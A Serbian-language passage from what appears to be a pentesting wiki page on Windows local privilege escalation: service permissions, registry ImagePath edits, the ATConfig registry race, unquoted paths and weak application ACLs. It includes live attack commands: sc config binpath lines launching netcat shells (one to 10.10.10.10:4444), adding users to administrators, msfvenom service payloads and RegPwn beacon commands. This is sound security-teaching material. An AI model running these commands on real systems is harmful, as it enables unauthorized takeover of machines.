Za prilagođenu WCF operaciju, pratite tok niske koju kontroliše pozivalac do bilo kog PowerShell runspace-a. [`Pipeline.Commands.AddScript` dodaje tekst skripte](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), a [`Pipeline.Invoke` izvršava pipeline](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). [`netTcpBinding` sa Windows transportnim akreditivima](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) autentifikuje klijenta, ali ovlašćenje za pozivanje te **konkretne** operacije i efektivni identitet runspace-a moraju se proveriti zasebno. Putanja od ulaza pozivaoca sa nižim privilegijama do `AddScript` pod identitetom servisa sa višim privilegijama predstavlja granicu izvršavanja koda; sam port na kojem se osluškuje, autentifikovani klijent ili nekorišćeni metod u nepovezanom sklopu nisu dokaz. Statički pregledajte instalirani servis, ugovor, autorizaciju i podešavanja impersonacije, bez pozivanja krajnje tačke tokom popisivanja.

Okidači servisa omogućavaju Windowsu da pokrene servis kada se ispune određeni uslovi (aktivnost imenovane cevi/RPC krajnje tačke, ETW događaji, dostupnost IP adrese, priključivanje uređaja, osvežavanje GPO-a itd.). Čak i bez prava SERVICE_START često možete pokrenuti privilegovane servise aktiviranjem njihovih okidača. Tehnike popisivanja i aktiviranja pogledajte ovde:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-dijagnostički-servis-za-prikupljanje-podataka"></span><span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Dijagnostički servis Visual Studio-a

Instalacije Visual Studio-a sa C/C++ alatima mogu da sadrže `VSStandardCollectorService150`, dijagnostički servis konfigurisan da radi kao `LocalSystem`. [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) koristio je trku sa junction-om i vezom upravljača objekata za preusmeravanje resetovanja DACL-a servisa. Demonstrirana eskalacija takođe je zahtevala upotrebljivu putanju za MSI popravku komponente Visual Studio Setup WMI Provider i njenu ciljnu lokaciju `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe`. Komponenta je ispravljena u januaru 2024.

Za pasivnu početnu procenu pregledajte nalog i putanju binarne datoteke tog servisa, proverite da li postoji putanja do kompajlera komponente Setup WMI i potvrdite status zakrpe instalirane komponente. Sam zapis o servisu, verzija proizvoda Visual Studio ili datoteka kompajlera ne dokazuju da je sistem ranjiv. Za pregled nije potrebno pokretati servis niti postupak popravke.

Pribavite listu servisa:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>Dozvole

Možete koristiti **sc** da dobijete informacije o servisu.

```bash
sc qc <service_name>
```

Preporučuje se da imate binarnu datoteku **accesschk** iz paketa _Sysinternals_ kako biste proverili potreban nivo privilegija za svaki servis.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Preporučuje se da proverite da li „Authenticated Users“ mogu da izmene bilo koju uslugu:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Možete preuzeti accesschk.exe za XP ovde](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="omogućite-servis"></span><span class="translation-source-anchor" id="enable-service"></span>Omogućavanje servisa

Ako dobijete ovu grešku (na primer, za SSDPSRV):

_Došlo je do sistemske greške 1058._\
_Servis ne može da se pokrene, bilo zato što je onemogućen, bilo zato što nema povezanih uređaja koji su omogućeni._

Možete ga omogućiti pomoću

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Imajte u vidu da servis upnphost zavisi od SSDPSRV da bi radio (za XP SP1)**

**Još jedno zaobilazno rešenje** za ovaj problem jeste pokretanje:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="izmena-putanje-binarne-datoteke-servisa"></span><span class="translation-source-anchor" id="modify-service-binary-path"></span>**Izmena putanje do izvršne datoteke servisa**

U slučaju kada grupa „Authenticated users“ ima dozvolu **SERVICE_ALL_ACCESS** nad servisom, moguće je izmeniti putanju do izvršne datoteke tog servisa. Za izmenu i izvršavanje koristite **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Ponovno pokretanje servisa

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

Privilegije se mogu povećati zahvaljujući različitim dozvolama:

- **SERVICE_CHANGE_CONFIG**: Omogućava promenu konfiguracije izvršne datoteke servisa.
- **WRITE_DAC**: Omogućava promenu dozvola, što zatim omogućava promenu konfiguracije servisa.
- **WRITE_OWNER**: Omogućava preuzimanje vlasništva i promenu dozvola.
- **GENERIC_WRITE**: Uključuje mogućnost promene konfiguracije servisa.
- **GENERIC_ALL**: Takođe uključuje mogućnost promene konfiguracije servisa.

Za otkrivanje i iskorišćavanje ove ranjivosti može se koristiti _exploit/windows/local/service_permissions_.

### <span class="translation-source-anchor" id="slabe-dozvole-nad-binarnim-datotekama-servisa"></span><span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Slabe dozvole nad izvršnim datotekama servisa

Ako se servis izvršava pod nalogom **`LocalSystem`**, **`LocalService`**, **`NetworkService`** ili privilegovanim domenskim nalogom, ali **korisnici sa niskim privilegijama mogu da izmene EXE datoteku servisa ili njen nadređeni direktorijum**, servis se često može preuzeti **zamenom izvršne datoteke i ponovnim pokretanjem servisa**.

**Proverite da li možete da izmenite izvršnu datoteku koju servis pokreće** ili imate **dozvolu za pisanje u direktorijumu** u kom se ona nalazi ([**DLL Hijacking**](dll-hijacking/index.html))**.**\
Pomoću **wmic** (nije u system32) možete dobiti spisak svih izvršnih datoteka koje servisi pokreću, a svoje dozvole proveriti pomoću **icacls**:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Takođe možete koristiti **sc** i **icacls**:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Potražite opasne ACL-ove dodeljene grupama **`Everyone`**, **`BUILTIN\Users`** ili **`Authenticated Users`**, posebno dozvole **`(F)`**, **`(M)`** ili **`(W)`** nad izvršnom datotekom servisa ili direktorijumom u kojem se ona nalazi. Praktičan postupak zloupotrebe je sledeći:<sup>[[27]](#references)</sup>

1. Potvrdite nalog pod kojim servis radi i putanju do izvršne datoteke pomoću `sc qc <service_name>`.
2. Potvrdite da je u binarnu datoteku moguće upisivati pomoću `icacls <path>`.
3. Zamenite binarnu datoteku servisa payloadom ili važećom zlonamernom binarnom datotekom servisa.
4. Ponovo pokrenite servis pomoću `sc stop <service_name> && sc start <service_name>` (ili sačekajte ponovno pokretanje sistema / okidač servisa).

Korisne automatizovane provere:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Ако сервис не дозвољава обичном кориснику да га поново покрене, проверите да ли се аутоматски покреће при подизању система, да ли има радњу у случају отказа која га поново покреће или га апликација која га користи може посредно активирати.

### <span class="translation-source-anchor" id="dozvole-za-izmenu-registra-usluga"></span><span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Дозволе за измену уноса сервиса у регистру

Треба да проверите да ли можете да измените било који унос сервиса у регистру.\
Можете да **проверите** своје **дозволе** над **уносом сервиса у регистру** овако:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

Prvobitni test dozvola bio je formulisan ovako:

Treba proveriti da li **Authenticated Users** ili **NT AUTHORITY\INTERACTIVE** imaju `FullControl` dozvole. Ako ih imaju, binarna datoteka koju servis izvršava može se izmeniti.

Proverite da li **Authenticated Users** ili **NT AUTHORITY\INTERACTIVE** imaju dozvole za upis u ključ registra određenog servisa. Sam ACL unos ne dokazuje da pristup zaista postoji: važni su unosi koji zabranjuju pristup, trenutni token i nasleđene dozvole. Prava nad ključem registra odvojena su od prava `SERVICE_CHANGE_CONFIG` i `SERVICE_START` nad objektom servisa. Za eskalaciju su takođe potrebni polje konfiguracije servisa koje se može iskoristiti, način da se servis pokrene i identitet pod kojim servis radi, a koji ima veće privilegije. Pogledajte Microsoftovu [referencu za prava nad ključevima registra](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) i [referencu za prava pristupa servisu](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Da biste promenili Path binarne datoteke koja se izvršava:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="trka-sa-simboličkim-linkom-u-registru-do-proizvoljnog-upisa-vrednosti-u-hklm-atconfig"></span><span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Trka sa simboličkom vezom u registru za proizvoljan upis vrednosti u HKLM (ATConfig)

Neke Windows funkcije pristupačnosti kreiraju **ATConfig** ključeve za pojedinačne korisnike, koje proces sa privilegijama **SYSTEM** kasnije kopira u ključ sesije u HKLM-u. **Trka sa simboličkom vezom** u registru može da preusmeri taj privilegovani upis na **bilo koju putanju u HKLM-u**, čime se dobija mogućnost proizvoljnog **upisa vrednosti** u HKLM.<sup>[[18]](#references)</sup>

Lokacije ključeva (primer: Tastatura na ekranu `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` sadrži spisak instaliranih funkcija pristupačnosti.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` čuva konfiguraciju koju korisnik može da menja.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` kreira se tokom prijavljivanja i prelaska na bezbednu radnu površinu, a korisnik može da upisuje u njega.

Tok zloupotrebe (CVE-2026-24291 / ATConfig):

1. Podesite vrednost **HKCU ATConfig** koju želite da SYSTEM upiše.
2. Pokrenite kopiranje tokom prelaska na bezbednu radnu površinu (npr. pomoću **LockWorkstation**), čime se pokreće tok AT brokera.
3. **Pobedite u trci** tako što ćete postaviti **oplock** na `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`; kada se oplock aktivira, zamenite ključ **HKLM Session ATConfig** **simboličkom vezom u registru** koja vodi do zaštićenog odredišta u HKLM-u.
4. SYSTEM upisuje vrednost koju je napadač izabrao na preusmerenu putanju u HKLM-u.

Kada steknete mogućnost proizvoljnog upisa vrednosti u HKLM, možete preći na lokalnu eskalaciju privilegija (LPE) prepisivanjem konfiguracionih vrednosti servisa:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/komandna linija)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Izaberite servis koji običan korisnik može da pokrene (npr. **`msiserver`**) i pokrenite ga nakon upisa. **Napomena:** javno dostupna implementacija eksploita **zaključava radnu stanicu** kao deo trke.

Primeri alata (RegPwn BOF / samostalni program):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="dozvole-appenddataaddsubdirectory-za-registar-servisa"></span><span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>Dozvole AppendData/AddSubdirectory za registar usluga

Ako imate ovu dozvolu nad registrom, to znači da **možete da kreirate podregistre u okviru njega**. U slučaju Windows usluga, to je **dovoljno za izvršavanje proizvoljnog koda:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="putanje-do-servisa-bez-navodnika"></span><span class="translation-source-anchor" id="unquoted-service-paths"></span>Putanje usluga bez navodnika

Ako putanja do izvršne datoteke nije navedena pod navodnicima, Windows će pokušati da izvrši svaki deo putanje koji se završava pre razmaka.

Na primer, za putanju _C:\Program Files\Some Folder\Service.exe_ Windows će pokušati da izvrši:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Navedite sve putanje servisa koje nisu pod navodnicima, izuzimajući one koje pripadaju ugrađenim Windows servisima:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Možete otkriti i iskoristiti** ovu ranjivost pomoću alata metasploit: `exploit/windows/local/trusted\_service\_path` Možete ručno napraviti binarnu datoteku servisa pomoću alata metasploit:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="radnje-oporavka"></span><span class="translation-source-anchor" id="recovery-actions"></span>Radnje pri otkazu

Windows omogućava korisnicima da odrede radnje koje će se preduzeti ako servis otkaže. Ova funkcija može da se podesi tako da upućuje na binarnu datoteku. Ako ta binarna datoteka može da se zameni, moguće je povećanje privilegija. Više detalja dostupno je u [zvaničnoj dokumentaciji](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## <span class="translation-source-anchor" id="ciljevi-skripti-planiranih-zadataka"></span><span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Skriptovi koje pokreću zakazani zadaci

Za omogućen zadatak koji pokreće `cmd.exe /c` sa datotekom `.bat` ili `.cmd`, proverite skript naveden u **argumentima radnje**, kao i `cmd.exe`. Isto važi za eksplicitni argument interpretera koji označava datoteku, kao što je PowerShell `-File`. Ako zakazana batch datoteka sadrži doslovan PowerShell poziv `-File`, proverite i ACL skripta na koji taj poziv upućuje; promenljive, uslovi i ulančavanje shell komandi zahtevaju ručno praćenje. Skript ili njegov nadređeni direktorijum u koji nalog koji pokreće zadatak može da piše ukazuje na mogućnost izvršavanja pod drugim nalogom samo ako se nalog pod kojim je zadatak podešen da se izvršava razlikuje od tog naloga i ako zadatak zaista stigne do te radnje. ACL koji dozvoljava samo dodavanje sadržaja može biti značajan za skriptove, ali raniji `exit` ili drugi tok izvršavanja može učiniti dodate redove nedostižnim. Pre nego što zaključite da je povećanje privilegija moguće, potvrdite efektivne ACL-ove, [kontekst izvršavanja zadatka](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), radni direktorijum, okidač i politiku kontrole aplikacija. Popisivanje ne bi trebalo da menja skript niti da pokreće zadatak.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Imenovani tokovi u dostupnim datotekama

Na NTFS-u, čitljiva datoteka može imati imenovani `:$DATA` tok čiji se sadržaj ne prikazuje pri običnom izlistavanju direktorijuma. Za mali, relevantan skup dostupnih rezervnih kopija ili konfiguracionih datoteka, pregledajte **imena i veličine** tokova pre otvaranja bilo kakvog sadržaja; Windows ih prikazuje pomoću [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams), a PowerShell pomoću [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item). Ime toka koje ukazuje na tajnu predstavlja samo trag. Proverite efektivna prava čitanja datoteke, podršku sistema datoteka za tokove, da li tok sadrži upotrebljive akreditive i kom nalogu ti akreditivi zaista omogućavaju autentifikaciju. Tokom rutinskog popisivanja izbegavajte rekurzivno skeniranje tokova i ispisivanje njihovog sadržaja.

## <span class="translation-source-anchor" id="ulazi-pomoćnog-programa-windows-driver-kit-koji-pokreću-planirani-zadaci"></span><span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Ulazne datoteke pomoćnog programa Windows Driver Kit-a u zakazanim zadacima

Opcioni Windows Driver Kit uključuje `StandaloneRunner.exe`, koji može da koristi `command.txt`, `reboot.rsf` i projektnu datoteku `working\rsf.rsf` iz direktorijuma iz kog se pokreće. Zakazani zadatak ili servis koji pokreće ovaj pomoćni program pod privilegovanim nalogom može pretvoriti mogućnost pisanja u te ulazne datoteke sa naloga niskih privilegija u izvršavanje komandi u kontekstu privilegovanog naloga, čak i kada je sama izvršna datoteka pomoćnog programa zaštićena. Potvrdite koji privilegovani proces koristi te datoteke i da **obe** prateće datoteke mogu da se naprave ili izmene; samo pronalaženje pomoćnog programa nije dovoljno.

Za zakazani zadatak proverite [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) njegove radnje i ACL-ove putanja do dve prateće datoteke. Ako za zadatak nije naveden radni direktorijum, direktorijum izvršne datoteke je samo trag koji treba proveriti, a ne dokaz o tome odakle zadatak čita ulazne datoteke. Mora biti ispunjen i preduslov koji se odnosi na radnu datoteku projekta. Proverite stvarni nalog pod kojim se zadatak izvršava, umesto da pretpostavite da se izvršava kao SYSTEM.

## <span class="translation-source-anchor" id="applications"></span>Aplikacije

### <span class="translation-source-anchor" id="installed-applications"></span>Instalirane aplikacije

Proverite **dozvole nad binarnim datotekama** (možda neku možete da zamenite i povećate privilegije) i nad **direktorijumima** ([DLL Hijacking](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="putanja-za-popravku-windows-agenta-checkmk"></span><span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Putanja za popravku Checkmk Windows agenta

[CVE-2024-0670](https://checkmk.com/werk/16361) pogađa starije Checkmk Windows agente koji su upisivali komandne datoteke u `C:\Windows\Temp`, a zatim izvršavali već postojeću datoteku zaštićenu od pisanja kada njena zamena nije uspela. Proizvođač je otklonio problem u verzijama 2.1.0p40, 2.2.0p23, 2.3.0b1 i 2.4.0b1. Proverite pun nivo instalirane zakrpe i da li se pogođena operacija agenta može pokrenuti; oznaka koja navodi samo granu, poput `2.1`, nije dovoljna da se utvrdi izloženost. Tokom enumeracije mogu se proveriti verzija, stanje servisa i dozvole za Temp bez kreiranja datoteka ili pokretanja komandi agenta.

#### <span class="translation-source-anchor" id="pregled-saml-servisa-adselfservice-plus"></span><span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>Provera SAML servisa ADSelfService Plus

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) pogađa ADSelfService Plus build 6210 i starije; proizvođač je otklonio problem u build-u 6211. Relevantan je samo ako je SAML SSO **omogućen sada ili je bio omogućen ranije**. Zapis o instaliranom proizvodu ili putanja servisa zato su samo trag, a ne potvrda ranjivosti: potvrdite tačan build, istoriju SAML konfiguracije, mrežnu dostupnost servisa i nalog pod kojim se izvršava. Izvršavanje koda preko servisa nasleđuje privilegije tog naloga; izvršavanje kao SYSTEM zahteva instancu koja radi kao SYSTEM. Čitljiv `OfflineBackup_*.ezip` u direktorijumu Backup proizvoda zaseban je trag o šifrovanoj rezervnoj kopiji, a ne dokaz da je moguće upotrebiti akreditive ili da postoji ova SAML ranjivost. Zabeležite njegovu putanju i prava pristupa bez raspakivanja tokom rutinske enumeracije.

#### <span class="translation-source-anchor" id="kontroler-jenkins-i-granice-naloga-domena"></span><span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Granice Jenkins kontrolera i domenskog naloga

Na Windows Jenkins kontroleru razlikujte dozvolu za kreiranje ili konfigurisanje posla od dozvole za njegovo pokretanje: [Jenkins ih dokumentuje kao zasebna prava `Job/Create`, `Job/Configure` i `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). Konfigurisani raspored ili udaljeni okidač mogu pružiti još jedan način pokretanja build-a, ali potvrdite da je taj način omogućen i da se build zaista izvršava. Izvršavanje se odvija pod identitetom kontrolera ili izabranog agenta, a sačuvani akreditivi mogu se koristiti samo ako posao ima pristup njihovom opsegu. Zasebno proverite pristup `JENKINS_HOME` metapodacima: Jenkins čuva materijal akreditiva i ključeve za šifrovanje u `credentials.xml`, `secrets/hudson.util.Secret` i `secrets/master.key` ([Jenkinsovo čuvanje tajni](https://www.jenkins.io/doc/developer/security/secrets/)). Njihovo prisustvo samo po sebi ne otkriva lozinku; potvrdite **pristup za čitanje potrebnih datoteka** i zasebnu putanju za ponovnu upotrebu naloga, bez ispisivanja tajni u deljeni izlaz. Ako taj nalog ima pravo upisa za `scriptPath` na AD korisničkom objektu, potvrdite da je putanja skripte upisiva i da postoji stvarna prijava ili zakazani proces koji je koristi i radi kao ciljni korisnik, pre nego što to smatrate izvršavanjem pod identitetom drugog korisnika. Dalja kontrola nad grupama zahteva zasebnu potvrdu efektivnih AD prava.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Identitet samostalno hostovanog agenta Azure Pipelines

Za Azure DevOps Server ili Azure Pipelines projekat razlikujte dozvolu da se pipeline **kreira ili uređuje** od dozvole da se **stavi u red za izvršavanje** i da se koristi izabrani skup agenata; [Microsoft dokumentuje dozvole za pipeline](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) i [autorizaciju skupa agenata](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops) nezavisno. Ako nalog sa nižim privilegijama može da pošalje korak sa skriptom i pokrene taj pipeline na samostalno hostovanom Windows agentu, korak se izvršava pod [konfigurisanim nalogom operativnog sistema agenta](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Proverite konkretan pipeline, ograničenja grane i resursa, autorizovani skup agenata, posao koji može da se izvrši i identitet servisa agenta pre nego što tvrdite da je moguć prelazak na drugog korisnika ili SYSTEM. Instalirani agent, uloga u projektu ili pravo upisa u repozitorijum sami po sebi samo su trag; tokom pasivne enumeracije pregledajte dozvole i metapodatke lokalnog servisa bez pokretanja build-a.

#### <span class="translation-source-anchor" id="akreditivi-za-microsoft-entra-connect-sync"></span><span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Akreditivi Microsoft Entra Connect Sync

[Microsoft pravi razliku](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) između **ADSync servisnog naloga**, koji pokreće servis za sinhronizaciju i pristupa njegovoj SQL bazi podataka, i **AD DS konektorskog naloga**, čije dozvole nad direktorijumom zavise od konfigurisanih funkcija sinhronizacije. Akreditivi konektora čuvaju se šifrovani u toj bazi podataka, a materijal ključa je [zaštićen pomoću DPAPI-ja pod ADSync servisnim nalogom](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). Instalirani servis za sinhronizaciju, lokalna grupa čiji naziv sugeriše administratorska prava ili sama vidljivost baze podataka ne potvrđuju da se akreditivi mogu dešifrovati niti da je moguća eskalacija privilegija u domenu. Zasebno proverite stvarna prava čitanja baze podataka, pristup servisnom nalogu i ključu, raspored instalacije i SQL komponenti, konfigurisani identitet konektora i efektivne AD privilegije tog identiteta. Rutinska enumeracija treba da prikazuje samo metapodatke servisa i pristupa, a ne da upitima pribavlja ili ispisuje sačuvane tajne.

#### <span class="translation-source-anchor" id="dozvole-za-dll-ove-za-podršku-upravljačkog-programa-štampača"></span><span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Dozvole za DLL datoteke podrške upravljačkog programa štampača

Instalirani upravljački program štampača može da čuva DLL datoteke podrške u `C:\ProgramData` i učitava ih u procesu štampanja sa višim privilegijama. Proverite ACL-ove konkretnog direktorijuma upravljačkog programa i DLL datoteka, uključujući nadređene direktorijume i tačke preusmeravanja, čak i ako je WMI enumeracija štampača odbijena. Za [problem sa Ricoh upravljačkim programom štampača CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1), prijavljena putanja bila je `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; [prvobitna objava](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) opisuje učitavanje DLL datoteka od strane `PrintIsolationHost.exe`. ACL koji dozvoljava pisanje samo je trag: proverite efektivno pravo upisa nakon uzimanja u obzir stavki koje ga zabranjuju, da li je odgovarajući upravljački program instaliran i učitava datoteku pod privilegovanim identitetom, kao i da li su ažurirani upravljački program proizvođača ili bezbednosni program već otklonili problem u instalaciji. Ne zaključujte da ranjivost postoji samo na osnovu naziva direktorijuma ili verzije upravljačkog programa.

### <span class="translation-source-anchor" id="dozvole-za-upisivanje"></span><span class="translation-source-anchor" id="write-permissions"></span>Dozvole za pisanje

Proverite da li možete da izmenite neku konfiguracionu datoteku tako da se pročita neka posebna datoteka ili da izmenite neku binarnu datoteku koju će izvršiti administratorski nalog (schedtasks).

Jedan od načina da pronađete slabe dozvole za direktorijume/datoteke u sistemu jeste sledeći:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Automatsko učitavanje Notepad++ dodatka radi održavanja pristupa i izvršavanja koda

Notepad++ automatski učitava svaki DLL dodatka iz podfascikli `plugins`. Ako postoji prenosiva instalacija ili kopija instalacije u koju se može pisati, postavljanje zlonamernog dodatka omogućava automatsko izvršavanje koda unutar `notepad++.exe` pri svakom pokretanju (uključujući pokretanja iz `DllMain` i pozive povratnih funkcija dodatka).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="pokretanje-pri-pokretanju"></span><span class="translation-source-anchor" id="run-at-startup"></span>Pokretanje pri startovanju

**Proverite da li možete da prepišete neki zapis u registru ili binarnu datoteku koju će izvršiti drugi korisnik.**\
**Pročitajte** **sledeću stranicu** da biste saznali više o zanimljivim **lokacijama za automatsko pokretanje koje omogućavaju eskalaciju privilegija**:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Drajveri

Potražite moguće **neobične/ranjive drajvere trećih strana**.

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

